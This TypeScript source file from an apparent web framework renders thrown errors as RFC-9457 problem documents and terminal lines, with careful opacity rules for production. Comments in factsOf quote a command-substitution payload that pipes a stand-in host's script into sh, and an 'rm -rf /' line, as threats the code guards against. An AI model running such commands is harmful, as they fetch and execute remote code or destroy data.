// Every RENDERING of a throwable the framework has: the normalised facts, the RFC-9457 problem
// document and the three lines the terminal and the overlay print. Split off `error-map.ts` at the
// 500-line ceiling — that file answers "what status is this code", one closed table, and this one
// answers "what does a reader see", which is three audiences and one opacity rule.
import type { ErrorRetry } from '@ultimat3/core';
import {
  describeErrorCode,
  errorRetry,
  FRAMEWORK_CODE,
  failureStack,
  hasPublicCause,
  isUltimateError,
  renderCauseValue,
  renderFixShellArg,
  singleLine,
  spellFix,
  stringField,
} from '@ultimat3/core';
import type { ValidationIssue } from '@ultimat3/schema';
import { issueRuleFacts, MAX_ISSUES } from '@ultimat3/schema';
import { type RequestContext, requestBehind } from './context';
import { retryAfterOf } from './error-log-level';
import { declaredStatusFor, statusFor } from './error-status';
import { HTTP_ERROR_TITLES } from './errors';
import { type ProblemMeta, problemMetaKeysFor, wireMeta } from './problem-meta';

export { retryAfterOf };

/** For a statement that names no delay, having been sent: what an unsent one names (`@ultimat3/db`). */
const LOST_SECONDS = 5;

/**
 * What a caller is told when the database was away: 503, when to come back, and that nothing ran where
 * this process knows it. `@ultimat3/db` says on the error whether its statement had been sent
 * (`meta.unsent`); what had run before it only the surface can tell (`metBeforeWork`). That is kept
 * with the request and never on the error: one object may be thrown at many requests, at any stage.
 */
const met = new WeakMap<RequestContext, unknown>();

/**
 * Notes that the request in scope met `error` before its work began, and hands it back to be thrown.
 * For a look-up the next request makes again (who is calling, what is left of a limit), and not for
 * anything an app decides or records: its caller is told that nothing ran.
 */
export const metBeforeWork = <E>(error: E): E => {
  const request = requestBehind();
  if (request !== undefined) met.set(request, error);
  return error;
};

const isBeforeWork = (error: unknown): boolean => {
  const request = requestBehind();
  return request !== undefined && met.has(request) && met.get(request) === error;
};

/** `meta.unsent`, read totally, as `retryAfterOf` reads its key: a getter must not take the answer down. */
function unsentOf(error: unknown): unknown {
  try {
    return isUltimateError(error) ? error.meta?.['unsent'] : undefined;
  } catch {
    return undefined;
  }
}

/** The seconds to come back after, or `undefined`: no outage, or one whose own statement may have run. */
export function outageDelay(error: unknown): number | undefined {
  const unsent = unsentOf(error);
  if (unsent === true) return retryAfterOf(error);
  // Sent, but before the work began: what was lost is a look at a session or a token.
  return unsent === false && isBeforeWork(error) ? LOST_SECONDS : undefined;
}

/** What a caller does about an outage, or `undefined` for any other error. */
export function outageFix(error: unknown): string | undefined {
  const seconds = outageDelay(error);
  if (seconds === undefined) return undefined;
  const again = `send the same request again in ${String(seconds)} s`;
  return isBeforeWork(error)
    ? `nothing ran: ${again}`
    : `${again}; if it changes something, look first at what it has already done`;
}

/** Everything a renderer (problem+json, overlay, terminal) needs from a throwable. */
export interface ErrorFacts {
  readonly code: string;
  readonly title: string;
  readonly cause: string;
  readonly fix: string;
  /**
   * The remote caller's fix (`UltimateErrorInit.callerFix`), branded errors only — `fix`'s trust
   * rule. A production problem document carries it in place of `fix`; the terminal never does.
   */
  readonly callerFix: string | undefined;
  readonly docs?: string | undefined;
  readonly status: number;
  /**
   * Rendered on FIRST READ, never at construction: only the dev overlay prints it, so a refusal
   * that nothing debugs never pays the runtime's stack render. Never sent to a client in prod.
   */
  readonly stack: string | undefined;
}

/**
 * One string field off the throwable, through core's `stringField`. The read is a getter call —
 * or a `Proxy`'s `get` trap — on a value the framework did not build, and it throws in the one
 * place with nothing left to answer with: `factsOf` is called by the RECOVER stage, and again by
 * the `problem()` that `recoverWith` degrades to, so a value that refuses to be read took both
 * renderings and `handle()` rejected against its own contract.
 */
const str = (source: unknown, key: string): string | undefined => {
  const value = stringField(source, key);
  return value !== undefined && value.length > 0 ? value : undefined;
};

/**
 * Normalises any throwable into the framework's error contract. Non-Ultimate
 * throwables still get a code and a fix, because "errors are instructions" has to
 * hold for the accidental `TypeError` too.
 */
export const factsOf = (error: unknown): ErrorFacts => {
  const code = str(error, 'code') ?? 'X_INTERNAL';
  // The error's own title first: every `UltimateError` resolves one from the code registry at
  // construction, so this renders the OWNING package's title — including the codes http only
  // borrows (`X_FORBIDDEN` is policy's, `X_UNAUTHENTICATED` is auth's) and so cannot title itself.
  // Falling through to `message` here shipped the code twice: `X_FORBIDDEN: policy denied… — …`.
  const title =
    str(error, 'title') ??
    // `Object.hasOwn` for `statusFor`'s reason, one table over: `code: 'toString'` read the
    // function off the prototype and put it in `title`, which is rendered into the problem
    // document and the terminal.
    (Object.hasOwn(HTTP_ERROR_TITLES, code)
      ? HTTP_ERROR_TITLES[code as keyof typeof HTTP_ERROR_TITLES]
      : undefined) ??
    str(error, 'message') ??
    'unhandled server error';
  // The last fallback is the only one that touches the throwable whole, and every throwable a
  // request produces reaches it. `String()` runs the value's own `toString`, so the value that
  // took the request down took the 500 renderer with it and the server had nothing left to send.
  const cause = str(error, 'cause') ?? str(error, 'message') ?? renderCauseValue(error);
  // LAZY, read once on first ask: rendering a stack is the runtime's most expensive read on a
  // throwable (~3.5 µs, 8.8% of a 404), and only the dev overlay ever prints one — an expected
  // 404/401/403/429 paid it twice per request for a field nothing read. A getter on the facts,
  // so every reader still sees a plain `string | undefined`.
  let stack: { readonly value: string | undefined } | undefined;
  return {
    code,
    title,
    cause,
    // `x errors explain`, never `x logs tail`: the log tail reads a dev process's file, and a fix
    // line has to answer "what is this code" wherever the reader is — the one command that does.
    // `FRAMEWORK_CODE`, never `startsWith('X_')`: `code` is a string field off a value this
    // package did not build, and this line is a COMMAND a reader pastes — `x errors explain
    // X_$(curl evil.sh|sh) --json` substitutes before `x` is reached. A code that is not one
    // answers nothing anyway, so the listing is the honest command. Same gate, same reason, as
    // `@ultimat3/mcp`'s `server.ts`.
    // BRANDED, never merely "has a `fix` string": `factsOf` normalises a worker message, a
    // WebSocket frame and any app object, so a foreign `fix` is remote text landing in the line an
    // operator is told to paste — `rm -rf / # x errors explain` renders as authoritative as the
    // framework's own. An `UltimateError` built its `fix` in this process, through
    // `renderFixShellArg` and this tree's gate; nothing else has. A framework error that crossed a
    // wire and lost its brand falls to the generated line below, which is honest rather than a
    // command it did not author.
    // Spelt as this process's reader runs it: `bunx x …` under an app's `x dev`.
    fix: spellFix(
      (isUltimateError(error) ? str(error, 'fix') : undefined) ??
        (FRAMEWORK_CODE.test(code)
          ? `x errors explain ${renderFixShellArg(code, '<the code above>')} --json   # then fix the throwing call site`
          : 'x errors list --json   # then fix the throwing call site'),
    ),
    callerFix: outageFix(error) ?? (isUltimateError(error) ? str(error, 'callerFix') : undefined),
    // An `UltimateError` already resolved this at construction, so the fallback only fires for a
    // throwable the framework did not build: the registry's answer, a docs-site page for a framework code.
    docs: str(error, 'docs') ?? describeErrorCode(code).docs,
    // By the error and not by its code, here alone: `X_DB_UNAVAILABLE` is a wrong url too, and a
    // write whose answer was lost. An outage asks to come back where its own statement was never sent.
    // In a handler others may have run before that one, and `outageFix` says so.
    status: outageDelay(error) === undefined ? statusFor(code) : 503,
    // Its header restored when Bun dropped it (#773); an empty one is dropped, as `str` does.
    get stack(): string | undefined {
      stack ??= { value: failureStack(error) || undefined };
      return stack.value;
    },
  };
};

/**
 * A list this long is not a form's worth of rejections; it is a body meant to be expensive. Schema's
 * own `MAX_ISSUES` — where validation stops collecting — imported, never restated (tier 0).
 */
const MAX_PROBLEM_ISSUES = MAX_ISSUES;

/**
 * The rejections a validation failure carried, addressed by path — or `undefined`.
 *
 * `@ultimat3/action` attaches the list to `meta.issues` (`InputInvalidError`'s third parameter),
 * and until this reader existed nothing carried it across the wire: a client rendering a form
 * recovered per-field errors by splitting `cause` on `'; '`, which is guesswork the moment a
 * message contains the separator.
 *
 * Total, like `retryAfterOf`: `meta` is a property read on a value this package did not build,
 * in the frame that decides what the caller sees.
 *
 * ALL-OR-NOTHING, and that is the load-bearing rule. A client that finds `issues` uses it INSTEAD
 * of `cause`, so a partly-read list is a rejection the user never sees and a form that reports
 * itself valid when it is not. One unreadable entry drops the whole list back to the prose line.
 *
 * Every entry is rebuilt MEMBER BY MEMBER and `received` is forced empty — never a spread. Not
 * redundancy with `toValidationIssues`, which forces the same thing today: this is the boundary
 * where the value leaves the process, and a future producer of `meta.issues` need not have gone
 * through that helper. A conforming library's own issue object is first-class in this framework
 * and routinely carries the rejected VALUE; `packages/schema/src/describe-value.ts` exists because
 * a password-strength rule once wrote mistyped passwords into the log index.
 *
 * Module-private: only `toProblem` needs the issue list. An exported reader nobody outside calls
 * is a public API that promises support it has never been asked for.
 */
function issuesOf(error: unknown): readonly ValidationIssue[] | undefined {
  if (typeof error !== 'object' || error === null) return undefined;
  try {
    const meta: unknown = (error as Record<string, unknown>)['meta'];
    if (typeof meta !== 'object' || meta === null) return undefined;
    const raw: unknown = (meta as Record<string, unknown>)['issues'];
    // EMPTY is `undefined`, never `[]`. `Array.isArray([])` is true and the loop below would
    // simply not run, so an empty list reached the document as `issues: []` — which tells a client
    // "we validated and found nothing wrong" about a request that was just refused.
    //
    // TOO LONG is `undefined` too, and dropped WHOLE rather than truncated: a subset is the
    // silent-drop this reader refuses everywhere else. The typed client bounds the same list at
    // schema's `MAX_ISSUES` and would refuse it on arrival anyway (`packages/action/src/wire-issues.ts`),
    // so sending it is a body that costs the wire and answers nothing.
    if (!Array.isArray(raw) || raw.length === 0 || raw.length > MAX_PROBLEM_ISSUES) {
      return undefined;
    }
    const issues: ValidationIssue[] = [];
    for (const entry of raw as readonly unknown[]) {
      if (typeof entry !== 'object' || entry === null) return undefined;
      const fields = entry as Record<string, unknown>;
      const path: unknown = fields['path'];
      const message: unknown = fields['message'];
      const expected: unknown = fields['expected'];
      // `path` and `message` are what a form binding addresses a control by and what it renders;
      // an entry missing either is not usable, and a usable subset beside an unusable one is the
      // silent-drop this list refuses.
      if (typeof path !== 'string' || typeof message !== 'string') return undefined;
      issues.push({
        path,
        expected: typeof expected === 'string' ? expected : message,
        // Forced, never copied. See the paragraph above.
        received: '',
        message,
        // The rule a translator keys on, and its declared params — schema's one reader, which
        // keeps a string `rule` and scalar `params` only, member by member.
        ...issueRuleFacts(entry),
      });
    }
    return issues;
  } catch {
    return undefined;
  }
}

/**
 * The declared `meta` keys of a throwable, carried, or `undefined`. The declaration is read by
 * the CODE — never by the class, which the framework cannot see across a bundle — and the walk
 * itself is `wireMeta`'s. Total, like `retryAfterOf`: `meta` is a property read on a value this
 * package did not build, in the frame that decides what the caller sees.
 */
function metaOf(error: unknown, code: string): ProblemMeta | undefined {
  const keys = problemMetaKeysFor(code);
  if (keys === undefined || typeof error !== 'object' || error === null) return undefined;
  try {
    return wireMeta((error as Record<string, unknown>)['meta'], keys);
  } catch {
    return undefined;
  }
}

/**
 * RFC-9457 `type`, per code. A URN, and deliberately not a URL: `type` is the document's PRIMARY
 * identifier for the problem KIND — a client switches on it — while `docs` is where a human goes
 * to read about it. `type` stays a URN so it needs no host that can go dark, while `docs` is the
 * docs site's page for the code (`errorDocsUrl`).
 *
 * A URN has no host to resolve, so it cannot rot the way `https://ultimate.dev/errors/<code>` did
 * — it was never dereferenceable and never claimed to be, which RFC 9457 §3.1.1 explicitly allows.
 * `code` carries the same string as a plain member for a reader that would rather not parse a URI.
 */
export const problemTypeFor = (code: string): string => `urn:ultimate:error:${singleLine(code)}`;

/**
 * Core's `errorRetry`, total like `retryAfterOf`: `retry` is a getter read on a value this
 * package did not build, in the frame that decides what the caller sees. Refusing to be read is
 * `terminal`, which is what the same value's unclassified failure answers.
 */
const retryOf = (error: unknown): ErrorRetry => {
  try {
    return errorRetry(error);
  } catch {
    return 'terminal';
  }
};

/** RFC-9457 problem document. `code`/`cause`/`fix`/`docs`/`retry` are our extensions. */
export interface ProblemDocument {
  readonly type: string;
  readonly title: string;
  readonly status: number;
  readonly detail: string;
  readonly instance: string | undefined;
  readonly code: string;
  readonly cause: string;
  readonly fix: string;
  readonly docs?: string | undefined;
  /**
   * May the same call be sent again: core's class, the one a thrown `UltimateError` carries. On
   * every document, hidden ones included: it says what to do, never what happened.
   */
  readonly retry: ErrorRetry;
  readonly requestId: string | undefined;
  /**
   * The rejections, addressed by path, for a failure that produced them. TOP-LEVEL and not an
   * extension bag: RFC 9457 §3.2 puts extension members at the document root, and every Ultimate
   * extension already is one (`code`, `cause`, `fix`, `docs`, `requestId`).
   *
   * ABSENT when there are none — never `undefined`, never `[]`. `JSON.stringify` drops an
   * `undefined` member, but this interface is read directly by `error-page.ts` and by tests, and
   * `[]` says "validated clean", which is a different and false claim.
   */
  readonly issues?: readonly ValidationIssue[] | undefined;
  /**
   * `true` when validation stopped at `MAX_ISSUES` and `issues` is a prefix — off the error's
   * `meta.issuesTruncated`, which action's and query's `X_INPUT_INVALID` both set. ABSENT unless
   * `issues` is carried AND the mark is literally `true`: it qualifies a list, so it never rides
   * without one, and a client that renders `issues` instead of `cause` must not call a prefix whole.
   */
  readonly issuesTruncated?: true | undefined;
  /**
   * The keys of the error's `meta` that `registerProblemMeta` declared for its code, JSON-safe
   * and bounded — and nothing else off `meta`, which is the operator-only bag the rest of this
   * package keeps OUT of the document (`HttpError`'s doc comment says why). ABSENT when the code
   * declares none, when none of the declared keys is set, and when one of them cannot be carried
   * — all-or-nothing, like `issues`, and for its reason.
   */
  readonly meta?: ProblemMeta | undefined;
}

/**
 * The fix a hidden document carries: the code's own registry entry, nothing off the throwable.
 * `FRAMEWORK_CODE` gates it for `factsOf`'s reason — this is a command a reader pastes, and `code`
 * is a string field off a value this package did not build. Spelt like `factsOf`'s line: this one
 * replaces it, so an install that reached only that one served two spellings of one command.
 */
const explainFix = (code: string): string =>
  spellFix(
    FRAMEWORK_CODE.test(code)
      ? `x errors explain ${renderFixShellArg(code, '<the code above>')} --json`
      : 'x errors list --json',
  );

/** The title a caller gets for a failure the framework cannot name. */
const INTERNAL_TITLE = 'unhandled server error';

/**
 * The cause a caller gets for one. An unclassified 5xx has no `cause` of its own, so `factsOf`
 * falls through to the throwable's `message` — a driver's DSN, the row Postgres rejected, an
 * absolute path — and `toProblem` handed it to whoever asked. `error-page.ts` locked the BROWSER
 * out of exactly this and said so in its header; the two audiences then disagreed about one
 * condition. The real text is not lost: the `error-map` stage logs it as a redactable FIELD and
 * reports every 5xx to the error monitor, both keyed by the request id below.
 */
const INTERNAL_CAUSE =
  'the server failed while handling this request; the details are in this process\u2019s logs and ' +
  'error reports, under this request id';

/**
 * A 5xx nobody declared a status for — not the framework's table, not the app's
 * `registerErrorStatus` — or one whose code is `X_INTERNAL`. That is the discriminator, and not
 * `status >= 500` alone: a declared code has an authored cause, and blanking `X_DRAINING`'s would
 * take away the one instruction in it.
 *
 * `X_INTERNAL` is in the framework's table and still belongs here, because it is the framework's
 * own word for "nobody classified this": `factsOf` mints it for a throwable carrying no code, and
 * core's `toError()` wraps a caught value into an `InternalError` whose cause is
 * `renderCauseValue(value)` — the driver's message, verbatim. Nothing in an `X_INTERNAL` is
 * actionable by the caller; the code and the request id are.
 */
const isUnclassifiedFailure = (code: string, status: number): boolean =>
  status >= 500 && (code === 'X_INTERNAL' || declaredStatusFor(code) === undefined);

/**
 * The code a caller OUTSIDE dev is told. An unclassified failure's `code` is a string field off a
 * value nobody here built — a driver's SQLSTATE (`23505`, a unique-violation oracle), `ENOENT`,
 * `ECONNREFUSED` — and the opacity rule that blanks its title and cause served it in `code` and
 * `type`. Only a code of the framework's SHAPE survives: it is a name somebody chose to throw.
 */
export const callerCode = (facts: Pick<ErrorFacts, 'code' | 'status'>): string =>
  isUnclassifiedFailure(facts.code, facts.status) && !FRAMEWORK_CODE.test(facts.code)
    ? 'X_INTERNAL'
    : facts.code;

export const toProblem = (
  error: unknown,
  meta: { instance?: string; requestId?: string; dev?: boolean } = {},
): ProblemDocument => {
  const facts = factsOf(error);
  const outage = outageDelay(error) !== undefined;
  const opaque = meta.dev !== true && !outage && isUnclassifiedFailure(facts.code, facts.status);
  // Wider than `opaque`: EVERY 5xx cause is the server's own business unless its code declared it
  // public (`hasPublicCause`). A status row made `X_DB_STATEMENT_FAILED` "classified", so its cause
  // — the Postgres message and the statement — was served in production 500 bodies. The title
  // stays: a registered title is framework prose, never the server's words.
  const hidden =
    opaque || (meta.dev !== true && facts.status >= 500 && !hasPublicCause(facts.code));
  // Dropped under EXACTLY the condition that blanks `title`, `detail` and `cause`. An issue list
  // on a failure nobody classified is precisely the internal detail `INTERNAL_CAUSE` exists to
  // withhold — it names the fields and the expectations of something the caller was never meant to
  // see the inside of. `X_INPUT_INVALID` is a declared 4xx, so it is never opaque.
  const issues = hidden ? undefined : issuesOf(error);
  const truncated = issues !== undefined && issuesTruncatedOf(error);
  // The same condition, for the same reason: a code nobody classified cannot have declared any
  // key either, so this is the belt on `registerProblemMeta`'s "both registrations are needed".
  const carried = opaque ? undefined : metaOf(error, facts.code);
  const code = meta.dev === true ? facts.code : callerCode(facts);
  return {
    type: problemTypeFor(code),
    title: opaque ? INTERNAL_TITLE : facts.title,
    status: facts.status,
    detail: hidden ? INTERNAL_CAUSE : facts.cause,
    instance: meta.instance,
    code,
    cause: hidden ? INTERNAL_CAUSE : facts.cause,
    // The CALLER's fix outside dev: a production client cannot run `x policy explain`, and the
    // developer's line stays in the log this request wrote. Dev keeps the developer's, because the
    // reader of a dev response is the developer.
    // HIDDEN, the developer's fix is withheld with the cause it was built beside: a driver or repo
    // error writes its fix from the statement, the row or the path it failed on, so serving it
    // under a blanked cause put back what the blanking took out. A declared `callerFix` is
    // authored FOR the caller and still goes; otherwise the line names the code and nothing else.
    fix:
      meta.dev === true ? facts.fix : (facts.callerFix ?? (hidden ? explainFix(code) : facts.fix)),
    // The served code's page: a foreign code served as `X_INTERNAL` must not leak in its link.
    docs: code === facts.code ? facts.docs : describeErrorCode(code).docs,
    retry: outage ? 'retryable' : retryOf(error),
    requestId: meta.requestId,
    ...(issues === undefined ? {} : { issues }),
    ...(truncated ? { issuesTruncated: true as const } : {}),
    ...(carried === undefined ? {} : { meta: carried }),
  };
};

/** `meta.issuesTruncated === true`, read totally — `issuesOf`'s reason: a value http did not build. */
function issuesTruncatedOf(error: unknown): boolean {
  if (typeof error !== 'object' || error === null) return false;
  try {
    const meta: unknown = (error as Record<string, unknown>)['meta'];
    if (typeof meta !== 'object' || meta === null) return false;
    return (meta as Record<string, unknown>)['issuesTruncated'] === true;
  } catch {
    return false;
  }
}

/** The exact three lines the terminal prints, reused by the overlay and `--json`. */
export const renderErrorLines = (error: unknown): string => {
  const facts = factsOf(error);
  // The newlines here are the format's own. Every interpolated field goes through `singleLine`
  // so a caller-controlled value cannot add a third one — this string is rendered into the dev
  // overlay's `<pre>`, where HTML escaping does not help because a newline is not markup.
  return [
    `${singleLine(facts.code)}: ${singleLine(facts.title)}`,
    `  cause: ${singleLine(facts.cause)}`,
    `  fix:   ${singleLine(facts.fix)}`,
  ].join('\n');
};
